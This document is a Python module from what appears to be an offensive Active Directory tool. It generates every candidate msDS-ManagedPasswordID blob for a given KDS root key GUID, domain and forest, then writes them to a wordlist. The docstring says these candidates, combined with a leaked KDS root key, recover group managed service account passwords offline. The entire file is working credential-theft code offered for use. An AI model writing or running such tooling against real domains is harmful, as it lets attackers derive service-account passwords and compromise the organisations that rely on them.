"""
Module for generating msds-ManagedPasswordID candidate blobs.

Builds every L1/L2 index combination (0..31 each) for a given KDS root key
GUID, domain and forest, producing base64-encoded candidate password IDs.
These can be fed to the offline "compute" mode with a leaked KDS root key
to recover gMSA passwords without access to the original
msds-ManagedPasswordID attribute.
"""

import base64
import uuid


def generate_msds_managed_password_id(domain: str, forest: str, rkl: str) -> list:
    """
    Generates all L1/L2 index combinations of the msds-ManagedPasswordID
    structure for the given root key id.

    Args:
        domain: Domain name (e.g. "lab.local")
        forest: Forest name (e.g. "lab.local")
        rkl: KDS root key GUID string (e.g. "f06c3c8d-b2c2-4cc6-9a1a-8b3b3c82b9f0")

    Returns:
        List of 1024 base64-encoded candidate password IDs
    """
    try:
        guid = uuid.UUID(rkl)
    except ValueError, AttributeError, TypeError:
        raise ValueError(
            f"Failed to convert {rkl} into a valid guid. "
            "Use format like this - f06c3c8d-b2c2-4cc6-9a1a-8b3b3c82b9f0"
        )

    dsize = len(domain) * 2 + 2
    fsize = len(forest) * 2 + 2

    # Base structure: version=1, reserved="KDSK",
    # is_public_key=2, l0_index=2, root key GUID at offset 24
    base_array = bytearray(52 + dsize + fsize)
    base_array[0] = 1
    base_array[4] = 75  # 'K'
    base_array[5] = 68  # 'D'
    base_array[6] = 83  # 'S'
    base_array[7] = 75  # 'K'
    base_array[8] = 2
    base_array[12] = 2
    # .NET Guid.ToByteArray() uses mixed byte order for the first 3 groups,
    # which uuid.bytes_le matches exactly
    base_array[24:40] = guid.bytes_le

    candidates = []
    for l1 in range(32):
        for l2 in range(32):
            new_array = bytearray(base_array)

            new_array[16] = l1
            new_array[20] = l2
            new_array[44] = dsize
            new_array[48] = fsize

            index = 52
            for c in domain:
                # UTF-16LE character (little byte first), like the original C#
                new_array[index] = ord(c) & 0xFF
                index = index + 2

            index = 52 + dsize
            for c in forest:
                new_array[index] = ord(c) & 0xFF
                index = index + 2

            candidates.append(base64.b64encode(bytes(new_array)).decode("utf-8"))

    return candidates


def write_wordlist(domain: str, forest: str, rkl: str) -> str:
    """
    Generates all candidate password IDs and writes them to <rkl>.txt,
    one base64 string per line.

    Args:
        domain: Domain name
        forest: Forest name
        rkl: KDS root key GUID string

    Returns:
        Name of the created file
    """
    candidates = generate_msds_managed_password_id(domain, forest, rkl)

    filename = f"{rkl}.txt"
    with open(filename, "w", encoding="utf-8") as writer:
        writer.writelines(candidate + "\n" for candidate in candidates)

    return filename
